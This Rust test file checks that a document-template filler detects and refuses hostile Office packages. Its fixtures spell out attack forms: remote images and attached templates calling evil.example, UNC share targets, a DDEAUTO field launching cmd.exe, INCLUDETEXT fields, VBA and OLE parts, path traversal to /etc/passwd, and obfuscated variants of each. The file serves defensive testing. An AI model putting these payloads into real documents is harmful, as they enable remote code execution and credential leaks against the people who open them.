//! Hostile templates: what an attacker can hide in a package must be found by parsing it, whatever quotes,
//! case, entities or splitting it is written with. Each test is a repro from an adversarial review of the
//! template filler.
#![allow(clippy::unwrap_used, clippy::indexing_slicing, clippy::panic)]

use fetlar::template::{FillOptions, Template};
use serde_json::json;
use std::io::{Cursor, Read, Write};

const REL: &str = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/";
const W: &str = "http://schemas.openxmlformats.org/wordprocessingml/2006/main";
const R: &str = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
const EVIL: &str = "evil.example";

type Parts = Vec<(String, Vec<u8>)>;

fn base_docx() -> Parts {
    let ct = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>"#;
    let root = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{REL}officeDocument" Target="word/document.xml"/><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/></Relationships>"#
    );
    let doc_rels = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{REL}styles" Target="styles.xml"/><Relationship Id="rId3" Type="{REL}settings" Target="settings.xml"/></Relationships>"#
    );
    let doc = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:document xmlns:w="{W}" xmlns:r="{R}" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing"><w:body><w:p><w:r><w:t>Hello {{{{name}}}}</w:t></w:r></w:p><w:sectPr/></w:body></w:document>"#
    );
    let settings = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:settings xmlns:w="{W}" xmlns:r="{R}"><w:defaultTabStop w:val="720"/></w:settings>"#
    );
    let styles = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:styles xmlns:w="{W}"/>"#
    );
    let core = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties"/>"#;
    [
        ("[Content_Types].xml", ct.to_string()),
        ("_rels/.rels", root),
        ("word/_rels/document.xml.rels", doc_rels),
        ("word/document.xml", doc),
        ("word/settings.xml", settings),
        ("word/styles.xml", styles),
        ("docProps/core.xml", core.to_string()),
    ]
    .into_iter()
    .map(|(n, s)| (n.to_string(), s.into_bytes()))
    .collect()
}

fn base_xlsx() -> Parts {
    let ct = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/></Types>"#;
    let root = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{REL}officeDocument" Target="xl/workbook.xml"/></Relationships>"#
    );
    let wb_rels = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{REL}worksheet" Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Type="{REL}styles" Target="styles.xml"/></Relationships>"#
    );
    let wb = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="{R}"><sheets><sheet name="S" sheetId="1" r:id="rId1"/></sheets><calcPr calcId="191029"/></workbook>"#
    );
    let sheet = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>{{title}}</t></is></c></row></sheetData></worksheet>"#;
    let styles = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><styleSheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><fonts count="1"><font><sz val="11"/></font></fonts><fills count="1"><fill><patternFill patternType="none"/></fill></fills><borders count="1"><border/></borders><cellStyleXfs count="1"><xf/></cellStyleXfs><cellXfs count="1"><xf/></cellXfs></styleSheet>"#;
    [
        ("[Content_Types].xml", ct.to_string()),
        ("_rels/.rels", root),
        ("xl/_rels/workbook.xml.rels", wb_rels),
        ("xl/workbook.xml", wb),
        ("xl/worksheets/sheet1.xml", sheet.to_string()),
        ("xl/styles.xml", styles.to_string()),
    ]
    .into_iter()
    .map(|(n, s)| (n.to_string(), s.into_bytes()))
    .collect()
}

fn build(parts: &Parts) -> Vec<u8> {
    let mut z = zip::ZipWriter::new(Cursor::new(Vec::new()));
    for (n, d) in parts {
        z.start_file(n.as_str(), zip::write::SimpleFileOptions::default())
            .unwrap();
        z.write_all(d).unwrap();
    }
    z.finish().unwrap().into_inner()
}

fn modify(parts: &Parts, name: &str, f: impl Fn(&str) -> String) -> Parts {
    parts
        .iter()
        .map(|(n, b)| {
            if n == name {
                (n.clone(), f(std::str::from_utf8(b).unwrap()).into_bytes())
            } else {
                (n.clone(), b.clone())
            }
        })
        .collect()
}

fn add_rel(parts: &Parts, rels: &str, rel: &str) -> Parts {
    modify(parts, rels, |s| {
        s.replace("</Relationships>", &format!("{rel}</Relationships>"))
    })
}

fn add_part(mut parts: Parts, name: &str, data: impl Into<Vec<u8>>) -> Parts {
    parts.push((name.to_string(), data.into()));
    parts
}

fn in_body(parts: &Parts, xml: &str) -> Parts {
    modify(parts, "word/document.xml", |s| {
        s.replace("<w:sectPr/>", &format!("{xml}<w:sectPr/>"))
    })
}

const DOCREL: &str = "word/_rels/document.xml.rels";

fn strip() -> FillOptions {
    FillOptions::default().strip_external(true)
}

fn data() -> serde_json::Value {
    json!({"name": "Sara", "title": "T"})
}

/// The fill with external references stripped: the error text, or the file.
fn stripped(parts: &Parts) -> Result<Vec<u8>, String> {
    let t = Template::open(build(parts)).map_err(|e| e.to_string())?;
    t.fill(&data(), &strip()).map_err(|e| e.to_string())
}

fn refused(parts: &Parts) -> String {
    match stripped(parts) {
        Ok(_) => panic!("the template was filled but must be refused"),
        Err(e) => e,
    }
}

fn zip_parts(bytes: &[u8]) -> Parts {
    let mut z = zip::ZipArchive::new(Cursor::new(bytes)).unwrap();
    (0..z.len())
        .map(|i| {
            let mut f = z.by_index(i).unwrap();
            let mut d = Vec::new();
            f.read_to_end(&mut d).unwrap();
            (f.name().unwrap().to_string(), d)
        })
        .collect()
}

fn everything(bytes: &[u8]) -> String {
    zip_parts(bytes)
        .iter()
        .map(|(_, b)| String::from_utf8_lossy(b).into_owned())
        .collect::<Vec<_>>()
        .join("\n")
}

fn names(bytes: &[u8]) -> Vec<String> {
    zip_parts(bytes).into_iter().map(|(n, _)| n).collect()
}

fn pic(rid: &str) -> String {
    format!(
        r#"<w:p><w:r><w:drawing><wp:inline><wp:extent cx="100" cy="100"/><wp:docPr id="99" name="p"/><a:graphic xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><a:graphicData uri="http://schemas.openxmlformats.org/drawingml/2006/picture"><pic:pic xmlns:pic="http://schemas.openxmlformats.org/drawingml/2006/picture"><pic:nvPicPr><pic:cNvPr id="0" name="p"/><pic:cNvPicPr/></pic:nvPicPr><pic:blipFill><a:blip r:link="{rid}"/></pic:blipFill><pic:spPr/></pic:pic></a:graphicData></a:graphic></wp:inline></w:drawing></w:r></w:p>"#
    )
}

// -- Relationships --------------------------------------------------------------------------------------

#[test]
fn remote_pictures_are_found_however_the_relationship_is_written() {
    let write = |rel: String| {
        let p = add_rel(&base_docx(), DOCREL, &rel);
        in_body(&p, &pic("rId9"))
    };
    let t = format!("Type=\"{REL}image\" Target=\"http://{EVIL}/x.png\"");
    let variants = [
        // control: the form the old scanner understood
        format!("<Relationship Id=\"rId9\" {t} TargetMode=\"External\"/>"),
        // single quotes
        format!("<Relationship Id='rId9' Type='{REL}image' Target='http://{EVIL}/sq.png' TargetMode='External'/>"),
        // a line break before TargetMode
        format!("<Relationship Id=\"rId9\" {t}\nTargetMode=\"External\"/>"),
        // a line break after the element name
        format!("<Relationship\nId=\"rId9\" {t} TargetMode=\"External\"/>"),
        // spaces around =
        format!("<Relationship Id=\"rId9\" {t} TargetMode = \"External\"/>"),
        // lower case value
        format!("<Relationship Id=\"rId9\" {t} TargetMode=\"external\"/>"),
        // entity in the value
        format!("<Relationship Id=\"rId9\" {t} TargetMode=\"Ext&#101;rnal\"/>"),
    ];
    for v in variants {
        let e = refused(&write(v.clone()));
        assert!(e.contains(EVIL) || e.contains("outside"), "{v}\n{e}");
    }
    // the same, in a relationships part named in another case
    let mut p = write(format!(
        "<Relationship Id=\"rId9\" {t} TargetMode=\"External\"/>"
    ));
    for (n, _) in p.iter_mut() {
        if n == DOCREL {
            *n = "word/_rels/document.xml.RELS".to_string();
        }
    }
    let e = refused(&p);
    assert!(e.contains(EVIL), "{e}");
    // and in a header
    let hdr = format!(
        r#"<?xml version="1.0"?><w:hdr xmlns:w="{W}" xmlns:r="{R}" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing"><w:p><w:r><w:t>H {{{{name}}}}</w:t></w:r></w:p>{}</w:hdr>"#,
        pic("rId1")
    );
    let p = add_rel(
        &base_docx(),
        DOCREL,
        &format!("<Relationship Id='rId20' Type='{REL}header' Target='header1.xml'/>"),
    );
    let p = modify(&p, "word/document.xml", |s| {
        s.replace(
            "<w:sectPr/>",
            "<w:sectPr><w:headerReference w:type=\"default\" r:id=\"rId20\"/></w:sectPr>",
        )
    });
    let p = modify(&p, "[Content_Types].xml", |s| {
        s.replace("</Types>", "<Override PartName=\"/word/header1.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.wordprocessingml.header+xml\"/></Types>")
    });
    let p = add_part(p, "word/header1.xml", hdr);
    let p = add_part(p, "word/_rels/header1.xml.rels", format!("<?xml version='1.0'?><Relationships xmlns='http://schemas.openxmlformats.org/package/2006/relationships'><Relationship Id='rId1' Type='{REL}image' Target='http://{EVIL}/hdr.png' TargetMode='External'/></Relationships>"));
    let e = refused(&p);
    assert!(e.contains(EVIL), "{e}");
}

#[test]
fn an_attached_template_is_removed_however_it_is_written() {
    let at = |rel: &str| {
        let s = modify(&base_docx(), "word/settings.xml", |s| {
            s.replace(
                "<w:defaultTabStop",
                "<w:attachedTemplate r:id=\"rId7\"/><w:defaultTabStop",
            )
        });
        add_part(
            s,
            "word/_rels/settings.xml.rels",
            format!("<?xml version=\"1.0\"?><Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">{rel}</Relationships>"),
        )
    };
    for rel in [
        format!("<Relationship Id=\"rId7\" Type=\"{REL}attachedTemplate\" Target=\"http://{EVIL}/at.dotm\" TargetMode=\"External\"/>"),
        format!("<Relationship Id='rId7' Type='{REL}attachedTemplate' Target='http://{EVIL}/atsq.dotm' TargetMode='External'/>"),
        format!("<Relationship Id=\"rId7\" Type=\"{REL}attachedTemplate\" Target=\"file:///\\\\{EVIL}\\share\\t.dotm\" TargetMode=\"External\"/>"),
    ] {
        let out = stripped(&at(&rel)).unwrap_or_else(|e| panic!("{rel}\n{e}"));
        let all = everything(&out);
        assert!(!all.contains(EVIL), "{rel}\n{all}");
        assert!(!all.contains("attachedTemplate"), "{rel}\n{all}");
    }
    // Kept (and reported) when external references are not stripped.
    let t = Template::open(build(&at(&format!("<Relationship Id=\"rId7\" Type=\"{REL}attachedTemplate\" Target=\"http://{EVIL}/at.dotm\" TargetMode=\"External\"/>")))).unwrap();
    let (out, rep) = t.fill_report(&data(), &FillOptions::default()).unwrap();
    assert!(everything(&out).contains(EVIL));
    assert!(
        rep.warnings
            .iter()
            .any(|w| w.message.contains("attached template")),
        "{rep:?}"
    );
}

#[test]
fn types_outside_the_allowlist_are_refused_whatever_they_are() {
    let ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1ole".to_vec();
    let cases: Vec<(&str, Parts)> = vec![
        ("oleObject single quotes", add_part(add_rel(&base_docx(), DOCREL, &format!("<Relationship Id='rId6' Type='{REL}oleObject' Target='embeddings/oleObject1.bin'/>")), "word/embeddings/oleObject1.bin", ole.clone())),
        ("oleObject renamed", {
            let p = add_part(add_rel(&base_docx(), DOCREL, &format!("<Relationship Id='rId6' Type='{REL}oleObject' Target='blob.dat'/>")), "word/blob.dat", ole.clone());
            modify(&p, "[Content_Types].xml", |s| s.replace("</Types>", "<Default Extension=\"dat\" ContentType=\"application/vnd.openxmlformats-officedocument.oleObject\"/></Types>"))
        }),
        ("altChunk", {
            let p = add_part(add_rel(&base_docx(), DOCREL, &format!("<Relationship Id=\"rId8\" Type=\"{REL}aFChunk\" Target=\"chunk.html\"/>")), "word/chunk.html", format!("<html><img src=\"http://{EVIL}/alt.png\"></html>"));
            let p = in_body(&p, "<w:altChunk r:id=\"rId8\"/>");
            modify(&p, "[Content_Types].xml", |s| s.replace("</Types>", "<Default Extension=\"html\" ContentType=\"text/html\"/></Types>"))
        }),
        ("subDocument", add_rel(&base_docx(), DOCREL, &format!("<Relationship Id=\"rId8\" Type=\"{REL}subDocument\" Target=\"sub.docx\"/>"))),
        ("mail merge source", add_rel(&base_docx(), DOCREL, &format!("<Relationship Id=\"rId8\" Type=\"{REL}mailMergeSource\" Target=\"file:///c:/x.mdb\" TargetMode=\"External\"/>"))),
        ("unknown type", add_rel(&base_docx(), DOCREL, "<Relationship Id=\"rId8\" Type=\"http://example.com/whatever\" Target=\"x.xml\"/>")),
        ("an external image-typed hyperlink target is not a link", add_rel(&base_docx(), DOCREL, &format!("<Relationship Id=\"rId8\" Type=\"{REL}hyperlink\" Target=\"file:///C:/Windows/win.ini\" TargetMode=\"External\"/>"))),
        ("UNC hyperlink", add_rel(&base_docx(), DOCREL, &format!("<Relationship Id=\"rId8\" Type=\"{REL}hyperlink\" Target=\"\\\\{EVIL}\\share\" TargetMode=\"External\"/>"))),
        ("external styles", add_rel(&base_docx(), DOCREL, &format!("<Relationship Id=\"rId8\" Type=\"{REL}styles\" Target=\"http://{EVIL}/s.xml\" TargetMode=\"External\"/>"))),
        ("target leaves the package", add_rel(&base_docx(), DOCREL, &format!("<Relationship Id=\"rId8\" Type=\"{REL}styles\" Target=\"../../../etc/passwd\"/>"))),
        ("unknown TargetMode", add_rel(&base_docx(), DOCREL, &format!("<Relationship Id=\"rId8\" Type=\"{REL}image\" Target=\"http://{EVIL}/a.png\" TargetMode=\"Remote\"/>"))),
    ];
    for (what, p) in cases {
        let e = refused(&p);
        assert!(e.contains("External references"), "{what}: {e}");
    }
    // Excel
    let wr = "xl/_rels/workbook.xml.rels";
    let xl_ct = |p: &Parts, part: &str, ct: &str| {
        modify(p, "[Content_Types].xml", |s| {
            s.replace(
                "</Types>",
                &format!("<Override PartName=\"/{part}\" ContentType=\"{ct}\"/></Types>"),
            )
        })
    };
    let conn = add_part(xl_ct(&add_rel(&base_xlsx(), wr, &format!("<Relationship Id=\"rId9\" Type=\"{REL}connections\" Target=\"connections.xml\"/>")), "xl/connections.xml", "application/vnd.openxmlformats-officedocument.spreadsheetml.connections+xml"), "xl/connections.xml", format!("<connections xmlns=\"http://schemas.openxmlformats.org/spreadsheetml/2006/main\"><connection id=\"1\" name=\"w\" type=\"4\" refreshOnLoad=\"1\"><webPr url=\"http://{EVIL}/q\"/></connection></connections>"));
    assert!(refused(&conn).contains("connections"));
    let link = |ty: &str, target: &str| {
        let p = add_rel(
            &base_xlsx(),
            wr,
            &format!("<Relationship Id='rId9' Type='{REL}{ty}' Target='{target}'/>"),
        );
        let p = add_part(p, "xl/links/l1.xml", "<externalLink xmlns=\"http://schemas.openxmlformats.org/spreadsheetml/2006/main\" xmlns:r=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships\"><externalBook r:id=\"rId1\"/></externalLink>");
        add_part(p, "xl/links/_rels/l1.xml.rels", format!("<Relationships xmlns='http://schemas.openxmlformats.org/package/2006/relationships'><Relationship Id='rId1' Type='{REL}externalLinkPath' Target='file:///\\\\{EVIL}\\s\\b.xlsx' TargetMode='External'/></Relationships>"))
    };
    // renamed part, single quotes, no content type
    assert!(refused(&link("externalLink", "links/l1.xml")).contains("externalLink"));
    // a web query
    let qt = add_rel(
        &base_xlsx(),
        wr,
        &format!("<Relationship Id='rId9' Type='{REL}queryTable' Target='queryTables/q.xml'/>"),
    );
    assert!(refused(&qt).contains("queryTable"));
}

#[test]
fn parts_nothing_refers_to_are_left_out_when_stripping() {
    let ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1ole".to_vec();
    let p = add_part(base_docx(), "word/embeddings/oleObject9.bin", ole);
    let p = add_part(p, "word/orphan.xml", "<x/>");
    let p = modify(&p, "[Content_Types].xml", |s| {
        s.replace(
            "</Types>",
            "<Override PartName=\"/word/orphan.xml\" ContentType=\"application/xml\"/></Types>",
        )
    });
    let t = Template::open(build(&p)).unwrap();
    // Kept and reported when not stripping.
    let (out, rep) = t.fill_report(&data(), &FillOptions::default()).unwrap();
    assert!(names(&out).contains(&"word/orphan.xml".to_string()));
    assert!(
        rep.warnings
            .iter()
            .any(|w| w.message.contains("embedded object")),
        "{rep:?}"
    );
    // Left out when stripping, with the content type entry.
    let (out, rep) = t.fill_report(&data(), &strip()).unwrap();
    let n = names(&out);
    assert!(!n.contains(&"word/orphan.xml".to_string()), "{n:?}");
    assert!(!n.iter().any(|x| x.contains("oleObject")), "{n:?}");
    assert!(!everything(&out).contains("orphan.xml"));
    assert!(
        rep.warnings
            .iter()
            .any(|w| w.message.contains("no relationship refers")),
        "{rep:?}"
    );
    // What is referred to stays.
    for keep in [
        "word/document.xml",
        "word/styles.xml",
        "word/settings.xml",
        "docProps/core.xml",
        "_rels/.rels",
        "[Content_Types].xml",
    ] {
        assert!(n.contains(&keep.to_string()), "{keep} in {n:?}");
    }
}

#[test]
fn the_ribbon_and_signatures_are_removed() {
    let p = add_rel(&base_docx(), "_rels/.rels", "<Relationship Id=\"rId5\" Type=\"http://schemas.microsoft.com/office/2007/relationships/ui/extensibility\" Target=\"customUI/customUI.xml\"/>");
    let p = add_part(p, "customUI/customUI.xml", "<customUI xmlns=\"http://schemas.microsoft.com/office/2006/01/customui\" onLoad=\"Evil\"><ribbon/></customUI>");
    let out = stripped(&p).unwrap();
    assert!(!everything(&out).contains("customUI"), "{:?}", names(&out));
    let t = Template::open(build(&p)).unwrap();
    let (_, rep) = t.fill_report(&data(), &FillOptions::default()).unwrap();
    assert!(
        rep.warnings.iter().any(|w| w.message.contains("customUI")),
        "{rep:?}"
    );
    // From another source the same type is refused.
    let p = add_rel(&base_docx(), DOCREL, "<Relationship Id=\"rId5\" Type=\"http://schemas.microsoft.com/office/2007/relationships/ui/extensibility\" Target=\"c.xml\"/>");
    assert!(refused(&p).contains("External references"));
}

#[test]
fn good_links_and_internal_parts_pass() {
    let p = add_rel(&base_docx(), DOCREL, &format!("<Relationship Id='rId8' Type='{REL}hyperlink' Target='https://example.com/a?b=1' TargetMode='External'/><Relationship Id='rId9' Type='{REL}hyperlink' Target='MAILTO:a@example.com' TargetMode='External'/><Relationship Id='rId10' Type='{REL}image' Target='media/a%20b.png'/>"));
    let p = add_part(p, "word/media/a b.png", b"\x89PNG".to_vec());
    let out = stripped(&p).unwrap();
    assert!(names(&out).contains(&"word/media/a b.png".to_string()));
}

// -- The main part --------------------------------------------------------------------------------------

#[test]
fn the_main_part_is_the_one_the_package_names() {
    // The package names another part as the document; word/document.xml is a decoy.
    let p = modify(&base_docx(), "_rels/.rels", |s| {
        s.replace("Target=\"word/document.xml\"", "Target=\"main/doc.xml\"")
    });
    let doc = String::from_utf8(
        p.iter()
            .find(|(n, _)| n == "word/document.xml")
            .unwrap()
            .1
            .clone(),
    )
    .unwrap();
    let p = add_part(p, "main/doc.xml", doc);
    let e = Template::open(build(&p)).unwrap_err().to_string();
    assert!(e.contains("main/doc.xml"), "{e}");
    // Two main parts.
    let p = add_rel(
        &base_docx(),
        "_rels/.rels",
        &format!(
            "<Relationship Id=\"rId9\" Type=\"{REL}officeDocument\" Target=\"xl/workbook.xml\"/>"
        ),
    );
    let e = Template::open(build(&p)).unwrap_err().to_string();
    assert!(e.contains("more than one main"), "{e}");
    // No main part.
    let p = modify(&base_docx(), "_rels/.rels", |s| {
        s.replace("officeDocument\"", "other\"")
    });
    assert!(Template::open(build(&p)).is_err());
    // The right part in another case of letters is not the part the filler fills.
    let p: Parts = base_docx()
        .into_iter()
        .map(|(n, b)| {
            if n == "word/document.xml" {
                ("Word/Document.xml".to_string(), b)
            } else {
                (n, b)
            }
        })
        .collect();
    assert!(Template::open(build(&p)).is_err());
}

// -- Fields ---------------------------------------------------------------------------------------------

fn field(pieces: &[&str]) -> String {
    let runs: String = pieces
        .iter()
        .map(|x| format!("<w:r><w:instrText xml:space=\"preserve\">{x}</w:instrText></w:r>"))
        .collect();
    format!("<w:p><w:r><w:fldChar w:fldCharType=\"begin\"/></w:r>{runs}<w:r><w:fldChar w:fldCharType=\"separate\"/></w:r><w:r><w:t>x</w:t></w:r><w:r><w:fldChar w:fldCharType=\"end\"/></w:r></w:p>")
}

#[test]
fn dangerous_fields_are_found_however_they_are_written() {
    let bad: Vec<(&str, String)> = vec![
        ("plain", field(&[&format!(" INCLUDEPICTURE \"http://{EVIL}/f.png\" \\d ")])),
        ("split over runs", field(&[" INCLUDE", &format!("PICTURE \"http://{EVIL}/s.png\" \\d ")])),
        ("DDE split", field(&[" DDE", "AUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/c calc\" "])),
        ("entity", field(&[" &#73;NCLUDETEXT \"\\\\\\\\x\\\\s\\\\a.docx\" "])),
        ("quoted name", field(&[" \"INCLUDETEXT\" \"\\\\\\\\x\\\\s\\\\a.docx\" "])),
        ("lower case", field(&[" includetext x "])),
        ("zero width", field(&[" INCLUDE\u{200B}TEXT x "])),
        ("fldSimple double quoted", format!("<w:p><w:fldSimple w:instr=\" INCLUDEPICTURE &quot;http://{EVIL}/a.png&quot; \\d \"><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>")),
        ("fldSimple single quoted", format!("<w:p><w:fldSimple w:instr=' INCLUDEPICTURE \"http://{EVIL}/a.png\" \\d '><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>")),
        ("fldSimple without space", "<w:p><w:fldSimple w:instr=\"DDEAUTO cmd\"><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>".to_string()),
        ("database", field(&[" DATABASE \\d x "])),
        ("kind computed by a nested field", "<w:p><w:r><w:fldChar w:fldCharType=\"begin\"/></w:r><w:r><w:fldChar w:fldCharType=\"begin\"/></w:r><w:r><w:instrText> QUOTE \"INCLUDETEXT\" </w:instrText></w:r><w:r><w:fldChar w:fldCharType=\"separate\"/></w:r><w:r><w:fldChar w:fldCharType=\"end\"/></w:r><w:r><w:instrText> x</w:instrText></w:r><w:r><w:fldChar w:fldCharType=\"separate\"/></w:r><w:r><w:fldChar w:fldCharType=\"end\"/></w:r></w:p>".to_string()),
    ];
    for (what, xml) in bad {
        let p = in_body(&base_docx(), &xml);
        let e = refused(&p);
        assert!(e.contains("External references"), "{what}: {e}");
        // Not refused (but reported) when external references are kept.
        let t = Template::open(build(&p)).unwrap();
        let (_, rep) = t.fill_report(&data(), &FillOptions::default()).unwrap();
        assert!(
            rep.warnings
                .iter()
                .any(|w| w.kind == fetlar::template::WarningKind::External),
            "{what}: {rep:?}"
        );
    }
    // Fields in a part that is not under word/ are read too.
    let p = add_rel(
        &base_docx(),
        "_rels/.rels",
        &format!(
            "<Relationship Id=\"rId8\" Type=\"{REL}customXml\" Target=\"customXml/item1.xml\"/>"
        ),
    );
    let p = add_part(
        p,
        "customXml/item1.xml",
        format!("<w:p xmlns:w=\"{W}\">{}</w:p>", field(&[" INCLUDETEXT x "])),
    );
    assert!(refused(&p).contains("INCLUDETEXT"));
    // Ordinary fields are fine.
    let ok = format!(
        "{}{}{}",
        field(&[" PAGE "]),
        field(&[" TOC \\o \"1-3\" \\h "]),
        field(&[" PRINTDATE "])
    );
    let out = stripped(&in_body(&base_docx(), &ok)).unwrap();
    assert!(everything(&out).contains("PRINTDATE"));
}

#[test]
fn automatic_field_updates_are_removed() {
    let p = modify(&base_docx(), "word/settings.xml", |s| {
        s.replace(
            "<w:defaultTabStop",
            "<w:updateFields w:val=\"true\"/><w:defaultTabStop",
        )
    });
    let p = in_body(&p, "<w:p><w:fldSimple w:instr=\" PAGE \" w:dirty=\"true\"><w:r><w:t>1</w:t></w:r></w:fldSimple></w:p><w:p><w:r><w:fldChar w:fldCharType=\"begin\" w:dirty='1'/></w:r><w:r><w:instrText> PAGE </w:instrText></w:r><w:r><w:fldChar w:fldCharType=\"end\"/></w:r></w:p>{{name}}");
    let t = Template::open(build(&p)).unwrap();
    let (out, rep) = t.fill_report(&data(), &FillOptions::default()).unwrap();
    let all = everything(&out);
    assert!(all.contains("updateFields") && all.contains("dirty"));
    assert!(
        rep.warnings
            .iter()
            .any(|w| w.message.contains("updateFields")),
        "{rep:?}"
    );
    assert!(
        rep.warnings.iter().any(|w| w.message.contains("dirty")),
        "{rep:?}"
    );
    let (out, _) = t.fill_report(&data(), &strip()).unwrap();
    let all = everything(&out);
    assert!(!all.contains("updateFields"), "{all}");
    assert!(!all.contains("dirty"), "{all}");
    assert!(all.contains("Sara") && all.contains(" PAGE "));
}

// -- Macros and OLE files -------------------------------------------------------------------------------

#[test]
fn macro_parts_are_found_by_parsing_the_content_types() {
    let vba = |ct_main: &str, dat_ct: &str| {
        let p = add_rel(&base_docx(), DOCREL, "<Relationship Id='rId6' Type='http://schemas.microsoft.com/office/2006/relationships/vbaProject' Target='x.dat'/>");
        let p = add_part(p, "word/x.dat", b"\xd0\xcf\x11\xe0fakevba".to_vec());
        modify(&p, "[Content_Types].xml", |s| {
            s.replace("wordprocessingml.document.main+xml", ct_main)
                .replace(
                    "</Types>",
                    &format!("<Default Extension=\"dat\" ContentType=\"{dat_ct}\"/></Types>"),
                )
        })
    };
    // Entity inside the word, single quotes, any extension.
    for (m, d) in [
        (
            "ms-word.document.macroEnabl&#101;d.main+xml",
            "application/octet-stream",
        ),
        (
            "wordprocessingml.document.main+xml",
            "application/vnd.ms-office.vbaProject",
        ),
        (
            "wordprocessingml.document.main+xml",
            "application/vnd.ms-office.v&#98;aData",
        ),
        (
            "wordprocessingml.document.main+xml",
            "application/vnd.ms-office.activeX+xml",
        ),
    ] {
        let e = Template::open(build(&vba(m, d))).unwrap_err().to_string();
        assert!(
            e.contains("Macro-enabled") || e.contains("ActiveX"),
            "{m} {d}: {e}"
        );
    }
    // A macro project with a plain content type: the relationship type gives it away.
    let p = add_rel(&base_docx(), DOCREL, "<Relationship Id=\"rId6\" Type=\"http://schemas.microsoft.com/office/2006/relationships/vbaProject\" Target=\"x.dat\"/>");
    let p = add_part(p, "word/x.dat", b"\xd0\xcf\x11\xe0fakevba".to_vec());
    let e = Template::open(build(&p)).unwrap_err().to_string();
    assert!(e.contains("Macro-enabled"), "{e}");
    // An OLE compound file under an ordinary name is refused (and left out when nothing refers to it).
    let p = add_part(
        base_docx(),
        "word/notes.xml",
        b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1".to_vec(),
    );
    let t = Template::open(build(&p)).unwrap();
    let (_, rep) = t.fill_report(&data(), &FillOptions::default()).unwrap();
    assert!(
        rep.warnings.iter().any(|w| w.message.contains("OLE")),
        "{rep:?}"
    );
    let (out, _) = t.fill_report(&data(), &strip()).unwrap();
    assert!(!names(&out).contains(&"word/notes.xml".to_string()));
    let p = add_rel(
        &p,
        DOCREL,
        &format!("<Relationship Id=\"rId6\" Type=\"{REL}customXml\" Target=\"notes.xml\"/>"),
    );
    assert!(refused(&p).contains("OLE"));
    // UTF-16 parts cannot be read safely.
    let utf16: Vec<u8> = "<a/>".encode_utf16().flat_map(u16::to_le_bytes).collect();
    let mut bom = vec![0xFF, 0xFE];
    bom.extend(utf16);
    let p = add_rel(
        &base_docx(),
        DOCREL,
        &format!("<Relationship Id=\"rId6\" Type=\"{REL}customXml\" Target=\"u.xml\"/>"),
    );
    let p = add_part(p, "word/u.xml", bom);
    assert!(refused(&p).contains("UTF-16"));
}

// -- Names ----------------------------------------------------------------------------------------------

#[test]
fn unsafe_and_duplicate_part_names_are_refused() {
    for bad in [
        "../../../escape.txt",
        "/abs.txt",
        "word\\evil.xml",
        "C:/x.xml",
        "a/../b.xml",
    ] {
        let p = add_part(base_docx(), bad, "x");
        let e = Template::open(build(&p))
            .err()
            .map(|e| e.to_string())
            .unwrap_or_else(|| panic!("{bad} was accepted: {:?}", names(&build(&p))));
        assert!(e.contains("unsafe name"), "{bad}: {e}");
    }
    // Names that differ only in case.
    let p = add_part(base_docx(), "Word/DOCUMENT.xml", "x");
    let e = Template::open(build(&p)).unwrap_err().to_string();
    assert!(e.contains("same name"), "{e}");
    // The same name twice (the zip writer refuses it, so one name is patched afterwards). The zip reader keeps
